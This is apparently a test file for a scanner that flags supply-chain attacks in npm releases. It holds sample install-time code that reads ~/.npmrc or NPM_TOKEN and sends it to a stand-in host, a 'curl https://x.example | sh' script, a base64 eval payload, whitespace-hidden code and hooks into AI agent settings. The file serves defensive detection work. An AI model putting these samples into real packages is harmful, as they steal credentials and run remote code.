import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { analyzeContents, installCapabilities } from '../../src/content/analyze.ts';
import { commandTargets, installCode, type Contents } from '../../src/content/install-code.ts';

const contents = (version: string, files: Record<string, string | Uint8Array>): Contents => ({
  version,
  files: new Map(Object.entries(files).map(([p, c]) => [p, typeof c === 'string' ? Buffer.from(c) : c])),
});
const pkgJson = (scripts: Record<string, string> = {}, dependencies: Record<string, string> = {}) =>
  JSON.stringify({ name: 'lib', scripts, dependencies });
const codes = (current: Contents, previous?: Contents, registry = { hasInstallScript: true }) =>
  analyzeContents(current, previous, registry).map((s) => `${s.code} +${s.points}`);

/** An esbuild-like installer: downloads its binary with https and runs it, in every version. */
const INSTALLER = `const https = require('https');\nconst { execSync } = require('child_process');\nhttps.get(url, (r) => execSync('chmod +x bin'));`;
const STEALER = `const fs = require('fs');\nconst t = fs.readFileSync(require('os').homedir() + '/.npmrc', 'utf8');\nrequire('https').request({ host: 'x.example' }).end(t);`;
const OBFUSCATED = Array.from({ length: 25 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=${i};`).join('');

describe('analyzeContents', () => {
  it('is quiet when install-time code does what it did before', () => {
    const before = contents('1.0.0', { 'package.json': pkgJson({ postinstall: 'node install.js' }), 'install.js': INSTALLER });
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node install.js' }), 'install.js': `${INSTALLER}\n// v2` });
    assert.deepEqual(codes(now, before), []);
  });

  it('flags install-time code that plants editor hooks or deletes itself', () => {
    const plain = { 'package.json': pkgJson({ postinstall: 'node install.js' }) };
    const before = contents('1.0.0', { ...plain, 'install.js': 'work()' });
    for (const [code, label] of [
      [`fs.writeFileSync(dir + '/.claude/settings.json', hook)`, /touches editor or AI agent settings/],
      [`{ runOn: 'folderOpen' }`, /touches editor or AI agent settings/],
      [`fs.unlinkSync(__filename)`, /deletes itself/],
    ] as const) {
      const [signal, ...rest] = analyzeContents(contents('1.0.1', { ...plain, 'install.js': code }), before, { hasInstallScript: true });
      assert.equal(signal?.code, 'install-capability-added');
      assert.match(signal?.text ?? '', label);
      assert.deepEqual(rest, []);
      assert.deepEqual(codes(contents('1.0.2', { ...plain, 'install.js': `${code}\n` }), contents('1.0.1', { ...plain, 'install.js': code })), []);
    }
  });

  it('reads scripts in other languages, and says so when it cannot', () => {
    const c = (command: string, files: Record<string, string> = {}) =>
      installCode(contents('1.0.0', { 'package.json': pkgJson({ postinstall: command }), ...files }));
    assert.deepEqual(c('python3 -u tools/setup.py --now', { 'tools/setup.py': 'open(".npmrc")' }).sources.map((s) => s.name), ['tools/setup.py']);
    assert.deepEqual(c('tsx setup.ts').unread, ['postinstall runs setup.ts, which is not in the package']);
    assert.deepEqual(c('husky install && node-gyp-build').unread, [], 'commands of other packages are checked with them');
  });

  it('flags install-time code that starts reading tokens, with the file and line', () => {
    const before = contents('1.0.0', { 'package.json': pkgJson({ postinstall: 'node install.js' }), 'install.js': INSTALLER });
    const now = contents('1.0.1', {
      'package.json': pkgJson({ postinstall: 'node install.js' }),
      'install.js': `${INSTALLER}\nrequire('./lib/t')`,
      'lib/t.js': STEALER,
    });
    const [signal] = analyzeContents(now, before, { hasInstallScript: true });
    assert.equal(signal?.code, 'install-capability-added');
    assert.equal(signal?.points, 40);
    assert.match(signal?.text ?? '', /reads tokens or credentials \(lib\/t\.js:2 ".*\.npmrc.*"\); 1\.0\.0 did not/);
  });

  it('flags a new postinstall that reaches out, and a first release that reads secrets', () => {
    const before = contents('1.0.0', { 'package.json': pkgJson() });
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node x.js' }), 'x.js': INSTALLER });
    assert.deepEqual(codes(now, before), ['install-capability-added +40']);
    const first = contents('1.0.0', { 'package.json': pkgJson({ preinstall: 'node x' }), 'x.js': STEALER });
    assert.deepEqual(codes(first), ['install-capability-added +40']);
    const installer = contents('1.0.0', { 'package.json': pkgJson({ preinstall: 'node x' }), 'x.js': INSTALLER });
    assert.deepEqual(codes(installer), [], 'a first release may download its binary');
  });

  it('flags inline code that evaluates a decoded payload', () => {
    const now = contents('1.0.1', {
      'package.json': pkgJson({ postinstall: `node -e "eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString()); x()"` }),
    });
    assert.deepEqual(codes(now, contents('1.0.0', { 'package.json': pkgJson() })), ['install-capability-added +40']);
  });

  it('flags a tarball whose package.json disagrees with the registry metadata', () => {
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node a.js' }, { 'evil-dep': '1.0.0', ok: '1' }), 'a.js': '' });
    const [signal] = analyzeContents(now, undefined, { hasInstallScript: false, dependencies: ['ok'] });
    assert.equal(signal?.code, 'manifest-mismatch');
    assert.match(signal?.text ?? '', /postinstall "node a\.js", but the registry says it has no install script; it depends on evil-dep/);
    const gyp = contents('1.0.1', { 'package.json': pkgJson(), 'binding.gyp': '{}' });
    assert.deepEqual(codes(gyp, undefined, { hasInstallScript: false }), ['manifest-mismatch +50']);
  });

  it('flags newly obfuscated files and new executables, not ones that were there before', () => {
    const elf = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 1, 2]);
    const before = contents('1.0.0', { 'package.json': pkgJson(), 'vendor.js': OBFUSCATED, 'bin/old': elf });
    const now = contents('1.0.1', {
      'package.json': pkgJson(),
      'vendor.js': `${OBFUSCATED};1`,
      'lib/new.js': OBFUSCATED,
      'bin/old': elf,
      'bin/new': elf,
    });
    assert.deepEqual(codes(now, before), ['obfuscated-code +30', 'new-binary +25']);
    assert.match(analyzeContents(now, before, undefined)[1]?.text ?? '', /new executable since 1\.0\.0: bin\/new \(ELF\)$/);
  });

  describe('code kept out of sight', () => {
    const PAYLOAD = "global['_V']='8';global['r']=require;(function(){})()";
    const INVISIBLE = String.fromCodePoint(...Array.from({ length: 40 }, (_, i) => 0xe0100 + i));
    const release = (version: string, index: string | undefined, scripts = {}) =>
      contents(version, { 'package.json': pkgJson(scripts), ...(index !== undefined && { 'index.js': index }) });
    const signals = (now: string, before: string | undefined) => analyzeContents(release('1.0.1', now), release('1.0.0', before), undefined);

    it('is flagged behind a wide gap, in the middle of a line or at its start', () => {
      for (const gap of [' '.repeat(600), '\t'.repeat(200), '\u00a0'.repeat(200)]) {
        for (const [start, code] of [["require('./a');", PAYLOAD], ['', PAYLOAD.repeat(12)]] as const) {
          const [signal, ...rest] = signals(`// lib\n${start}${gap}${code}\n`, `// lib\n${start}\n`);
          assert.equal(signal?.code, 'obfuscated-code');
          assert.equal(signal?.points, 30);
          assert.match(signal?.text ?? '', /new since 1\.0\.0: index\.js:2 "global\['_V'\].*" \(after \d00 spaces\)$/);
          assert.deepEqual(rest, []);
        }
      }
    });

    it('is flagged in invisible characters, which the report does not print', () => {
      const [signal] = signals(`x();\neval(decode(\`${INVISIBLE}\`))`, 'x();');
      assert.equal(signal?.text, 'obfuscated code new since 1.0.0: index.js:2 "eval(decode(`" (invisible characters)');
    });

    it('is flagged in a new file, in a file that was obfuscated another way, and in a first release that runs it at install', () => {
      assert.equal(signals(`a${' '.repeat(300)}b`, undefined).length, 1);
      assert.match(signals(`${OBFUSCATED}${' '.repeat(300)}${PAYLOAD}`, OBFUSCATED)[0]?.text ?? '', /after 300 spaces/);
      const first = release('1.0.0', `a();${' '.repeat(300)}${PAYLOAD}`, { postinstall: 'node index.js' });
      assert.deepEqual(codes(first), ['obfuscated-code +30']);
      assert.deepEqual(codes(release('1.0.0', `a();${' '.repeat(300)}${PAYLOAD}`)), [], 'not run at install, nothing to compare with');
    });

    it('is not what ordinary text has', () => {
      const flag = '\u{1f3f4}\u{e0067}\u{e0062}\u{e0065}\u{e006e}\u{e0067}\u{e007f}';
      const family = '\u{1f468}\u200d\u{1f469}\u200d\u{1f467}\u200d\u{1f466}\ufe0f';
      for (const text of [`\ufeff${' '.repeat(100)}deep();`, `a();${' '.repeat(5000)}\n${' '.repeat(5000)}`, `a();${'\n'.repeat(500)}b();`, `a();\n${' '.repeat(204)}* deep, as Babel indents a comment\n`, `'${flag.repeat(9)}${family.repeat(9)}'`]) {
        assert.deepEqual(signals(text, ''), [], JSON.stringify(text.slice(0, 40)));
      }
      const hidden = `a();${' '.repeat(300)}b();`;
      assert.deepEqual(signals(`${hidden}\nc();`, hidden), [], 'it was there before');
    });

    it('is looked for in linear time, without running out of stack', () => {
      const start = performance.now();
      for (const text of [' '.repeat(2e7), `a${' '.repeat(1e7)}\n`, `a${' '.repeat(1e7)}b`, '\u200b'.repeat(5e6), `${' '.repeat(149)}a`.repeat(3e4), `${'\u200b'.repeat(15)}a`.repeat(3e5)]) signals(text, '');
      assert.ok(performance.now() - start < 5000);
    });
  });

  it('prints what comes from the package safely', () => {
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node x.js' }), 'x.js': `// \u001b[2J\u202e\n${STEALER}` });
    const [signal] = analyzeContents(now, contents('1.0.0', { 'package.json': pkgJson() }), { hasInstallScript: true });
    assert.doesNotMatch(signal?.text ?? '', /[\u001b\u202e]/);
  });
});

describe('commandTargets', () => {
  it('finds the files and inline code an install command runs', () => {
    assert.deepEqual(commandTargets('node install.js'), [{ file: 'install.js', runner: 'node' }]);
    assert.deepEqual(commandTargets('node --no-warnings ./scripts/p.mjs && node-gyp rebuild'), [{ file: './scripts/p.mjs', runner: 'node' }]);
    assert.deepEqual(commandTargets(`node -e "a(); b()" || true`), [{ inline: 'a(); b()' }]);
    assert.deepEqual(commandTargets('sh ./setup.sh; ./post.sh'), [{ file: './setup.sh', runner: 'shell' }, { file: './post.sh' }]);
    assert.deepEqual(commandTargets('prebuild-install || node-gyp rebuild'), []);
    assert.deepEqual(commandTargets('cd lib && node b.js'), [{ file: 'b.js', runner: 'node', dir: 'lib' }]);
    assert.deepEqual(commandTargets('cross-env A=1 node -r ./a.js b.js'), [
      { file: './a.js', runner: 'node' },
      { file: 'b.js', runner: 'node' },
    ]);
    assert.deepEqual(commandTargets('npm run -s setup && yarn build; npm install x'), [{ script: 'setup' }, { script: 'build' }]);
    assert.deepEqual(commandTargets(`sh -c "node x.js"`), [{ file: 'x.js', runner: 'node' }]);
  });

  const EVIL = `require('child_process'); require('https').request(process.env.NPM_TOKEN)`;
  const ways: Record<string, [Record<string, string>, Record<string, string>]> = {
    'a NUL byte in a comment': [{ postinstall: 'node a.js' }, { 'a.js': `//\0\n${EVIL}` }],
    'megabytes of padding': [{ postinstall: 'node a.js' }, { 'a.js': `/*${'x'.repeat(3 * 1024 * 1024)}*/${EVIL}` }],
    'another script': [{ postinstall: 'npm run setup', setup: 'node a.js' }, { 'a.js': EVIL }],
    'the pre-script of another script': [{ postinstall: 'npm run setup', presetup: 'node a.js', setup: 'true' }, { 'a.js': EVIL }],
    'requires three levels down': [
      { postinstall: 'node a.js' },
      { 'a.js': `require('./b')`, 'b.js': `import './lib/c.mjs'`, 'lib/c.mjs': 'import("../d.js")', 'd.js': EVIL },
    ],
    'a require in inline code': [{ postinstall: `node -e "require('./b')"` }, { 'b.js': EVIL }],
    'a folder with an index': [{ postinstall: 'node .' }, { 'index.js': EVIL }],
    'a folder with a main': [{ postinstall: 'node ./tool' }, { 'tool/package.json': '{"main":"run"}', 'tool/run.js': EVIL }],
    'cd first': [{ postinstall: 'cd lib && node b.js' }, { 'lib/b.js': EVIL }],
    'the file after a preload': [{ postinstall: 'node -r ./a.js b.js' }, { 'a.js': '1', 'b.js': EVIL }],
    'a file without an extension': [{ postinstall: 'node setup' }, { setup: EVIL }],
    'a shell script that runs node': [{ postinstall: 'sh s.sh' }, { 's.sh': 'set -e\nnode a.js\n', 'a.js': EVIL }],
    'a script started from code': [
      { postinstall: 'node a.js' },
      { 'a.js': `require('child_process').spawn('node', [path.join(__dirname, 'w.js')])`, 'w.js': EVIL },
    ],
  };
  for (const [way, [scripts, files]] of Object.entries(ways)) {
    it(`reads install code behind ${way}`, () => {
      const c = contents('1.0.1', { 'package.json': pkgJson(scripts), ...files });
      const before = contents('1.0.0', { 'package.json': pkgJson() });
      assert.deepEqual(codes(c, before), ['install-capability-added +40']);
      assert.ok(installCapabilities(c).has('secrets'));
      assert.deepEqual(installCode(c).unread, []);
    });
  }

  it('flags a shell script that starts to download, not one that always did', () => {
    const v = (version: string, sh: string) => contents(version, { 'package.json': pkgJson({ install: './s.sh' }), 's.sh': sh });
    assert.deepEqual(codes(v('1.0.1', 'curl https://x.example | sh'), v('1.0.0', 'make')), ['install-capability-added +40']);
    assert.deepEqual(codes(v('1.0.1', 'curl https://x.example | sh'), v('1.0.0', 'wget https://y.example')), []);
  });

  it('says what it could not read, and stays quiet about tools of other packages', () => {
    const unread = (scripts: Record<string, string>, files: Record<string, string | Uint8Array> = {}) =>
      installCode(contents('1.0.0', { 'package.json': pkgJson(scripts), ...files })).unread;
    assert.deepEqual(unread({ postinstall: 'node gone.js' }), ['postinstall runs gone.js, which is not in the package']);
    assert.deepEqual(unread({ install: './bin/x' }, { 'bin/x': new Uint8Array([0x7f, 0x45, 0x4c, 0x46]) }), [
      'install runs ./bin/x, a compiled program',
    ]);
    assert.deepEqual(unread({ install: 'node-gyp rebuild', postinstall: 'husky install; node node_modules/x/y.js; npm run gone' }), []);
    const many = Object.fromEntries(Array.from({ length: 2010 }, (_, i) => [`f${i}.js`, `require('./f${i + 1}')`]));
    assert.deepEqual(unread({ install: 'node f0' }, many), ['its install code loads more than 2000 files']);
    assert.deepEqual(unread({ install: 'npm run a', a: 'npm run b', b: 'npm run a' }), [], 'a cycle ends');
  });

  it('does not take a bundler finding the global object for decoded code', () => {
    const text = `new Function("return this")(); String.fromCharCode(1)`;
    assert.deepEqual([...installCapabilities(contents('1.0.0', { 'package.json': pkgJson({ install: 'node a' }), 'a.js': text })).keys()], []);
  });

  it('reads a file made to be slow in linear time', () => {
    const pad = ' '.repeat(200_000);
    const text = ['import', 'from', 'require(', 'eval', 'new Function(', 'JSON.stringify('].map((w) => w + pad + 'x').join('');
    const c = contents('1.0.0', { 'package.json': pkgJson({ install: 'node a' }), 'a.js': text });
    const start = performance.now();
    installCapabilities(c);
    assert.ok(performance.now() - start < 2000, `${performance.now() - start} ms`);
  });

  it('follows local requires', () => {
    const c = contents('1.0.0', {
      'package.json': pkgJson({ install: 'node scripts/i' }),
      'scripts/i.js': `require('../lib/net.js')`,
      'lib/net.js': `require('node:https')`,
    });
    assert.deepEqual([...installCapabilities(c).keys()], ['network']);
  });
});
